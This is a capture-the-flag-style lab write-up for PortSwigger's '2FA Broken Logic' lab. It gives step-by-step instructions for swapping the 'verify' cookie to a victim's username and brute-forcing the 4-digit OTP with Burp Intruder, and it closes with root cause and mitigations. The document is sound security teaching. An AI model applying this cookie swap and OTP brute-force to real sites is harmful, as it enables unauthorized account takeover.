# Lab: 2FA Broken Logic

**Platform:** PortSwigger Web Security Academy

**Category:** Authentication Vulnerabilities

**Difficulty:** Practitioner

**Status:** ✅ Solved

---

# Lab Objective

Access Carlos's account by exploiting a flaw in the two-factor authentication (2FA) logic.

---

# Lab Information

### Attacker Credentials

```
Username: wiener
Password: peter
```

### Victim

```
Username: carlos
```

The application uses a 2FA verification process after successful username/password authentication.

---

# Vulnerability Overview

The application stores the username being verified inside the client-controlled cookie:

```
verify=<username>
```

Instead of determining the authenticated user from the server-side session.

Because the application trusts this cookie during both:

- OTP generation
- OTP verification

an attacker can generate a valid OTP challenge for another user and brute-force the verification code.

---

# Attack Flow

```
Login
      │
      ▼
GET /login2
      │
      ▼
Generate OTP
      │
      ▼
POST /login2
      │
      ▼
Verify OTP
```

The vulnerable application determines the account from:

```
verify=<username>
```

instead of using the authenticated server-side session.

---

# Step 1 - Login as Wiener

Login using the provided credentials.

```
Username: wiener
Password: peter
```

Burp Suite Proxy is enabled during the authentication process.

---

# Step 2 - Capture GET /login2

After successful login, capture the request:

```
GET /login2
```

Original Cookie

```
verify=wiener
session=xxxxxxxx
```

Send this request to **Repeater**.

---

# Step 3 - Generate Carlos's 2FA Challenge

Modify the cookie.

From

```
verify=wiener
```

To

```
verify=carlos
```

Send the request.

```
GET /login2
Cookie:
verify=carlos
```

This forces the server to generate a temporary 2FA challenge for Carlos.

---

# Step 4 - Logout

Logout from the current session.

---

# Step 5 - Login Again

Login again as

```
wiener
peter
```

When prompted for the 2FA code, enter any invalid value.

Example

```
1111
```

The purpose is only to generate the verification request.

---

# Step 6 - Capture POST /login2

Capture

```
POST /login2
```

Send it to **Intruder**.

Original request

```
POST /login2

Cookie:
verify=wiener
session=xxxxxxxx

mfa-code=1111
```

Modify

```
verify=carlos
```

---

# Step 7 - Configure Burp Intruder

Payload Position

```
mfa-code=§1111§
```

Payload Type

```
Numbers
```

Configuration

```
From : 0
To   : 9999
Step : 1

Minimum digits : 4
```

Burp generates

```
0000
0001
0002
...
9999
```

---

# Step 8 - Launch the Attack

Start the Intruder attack.

Observe the responses.

Normal responses

```
HTTP/2 200 OK
```

Successful response

```
HTTP/2 302 Found
```

Example

```
Payload

1965
```

Response

```
HTTP/2 302 Found

Location:
/my-account?id=carlos

Set-Cookie:
session=xxxxxxxx
```

The 302 response indicates the correct 2FA code has been found.

---

# Step 9 - Open Response in Browser

Right-click the successful response.

Select

```
Open response in browser
```

Burp automatically applies the new authenticated session.

---

# Step 10 - Access Carlos's Account

The browser is redirected to

```
/my-account?id=carlos
```

Result

```
Username: carlos
```

The lab is successfully solved.

---

# Why This Vulnerability Exists

The application trusts a client-controlled cookie:

```
verify=<username>
```

instead of securely binding the authentication workflow to the server-side session.

Because the username can be modified by the client, attackers can:

- generate OTP challenges for arbitrary users
- brute-force their verification code
- gain unauthorized access

---

# Root Cause

Broken Authentication Logic

The application relies on client-controlled data to determine which account is completing the second authentication factor.

---

# Impact

An attacker can:

- Generate OTP challenges for another user.
- Brute-force the OTP.
- Bypass 2FA.
- Access another user's account without knowing their password.

Severity:

```
High
```

---

# Mitigation

Never identify users using client-controlled parameters such as:

- Cookies
- Hidden Fields
- URL Parameters

Instead:

- Bind the authentication process to the server-side session.
- Associate each OTP with the authenticated session.
- Expire OTPs after a short period.
- Limit verification attempts.
- Implement account lockout and rate limiting.

---

# Mentor Notes

This lab demonstrates an important security principle:

> **Authentication state must never rely on client-controlled data.**

The vulnerable application uses the following workflow:

```
verify cookie
        │
        ▼
Generate OTP
        │
        ▼
Verify OTP
```

Because the attacker controls the cookie, they control which account receives the authentication challenge.

A secure implementation should instead use:

```
Authenticated Session
        │
        ▼
Generate OTP
        │
        ▼
Verify OTP
```

The authenticated session—not a client-controlled cookie—must determine the account associated with the authentication flow.

---

# Learning Points

- Broken Authentication
- 2FA Logic Flaw
- Cookie Manipulation
- Burp Repeater
- Burp Intruder
- OTP Brute Force
- HTTP 302 Response Analysis
- Authentication Workflow Analysis
- Client-side Trust Issues

---

# Tools Used

- Burp Suite Professional
- Burp Repeater
- Burp Intruder
- Chromium Browser

---

# References

PortSwigger Web Security Academy

Authentication Vulnerabilities

Lab: 2FA Broken Logic
